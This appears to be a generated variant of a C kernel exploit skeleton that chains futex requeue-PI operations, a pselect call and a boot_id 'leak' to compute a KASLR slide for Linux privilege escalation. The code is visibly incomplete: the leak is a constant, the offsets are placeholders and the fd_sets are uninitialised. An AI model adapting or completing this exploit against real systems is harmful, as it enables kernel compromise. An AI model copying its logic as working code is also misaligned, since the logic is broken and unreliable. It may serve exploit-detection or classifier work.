/* Variant: renamed fd_sets/helpers, different macro names for slide. */
#include <stdint.h>
#include <sys/select.h>
static uint32_t w1, w2, chain;
extern int futex_op(void *, int, int, void *, void *, int);
extern int open(const char *, int);
#define MY_BOOTID_DATA OFF_BOOT_ID_DATA
uint64_t kaslr_slide, stext;
static unsigned long fake_lock;
void go(void) {
  fd_set a, b, c;
  futex_op(&chain, FUTEX_LOCK_PI, 0, 0, 0, 0);
  futex_op(&w1, FUTEX_WAIT_REQUEUE_PI, 0, 0, &w2, 0);
  futex_op(&w1, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &w2, 0);
  if (fake_lock) pselect(256, &a, &b, &c, 0, 0);
  int fd = open("/proc/sys/kernel/random/boot_id", 0);
  uint64_t leaked = MY_BOOTID_DATA;
  stext = leaked - 0x1234;
  kaslr_slide = stext - 0xffffffULL;
  (void)fd;
}
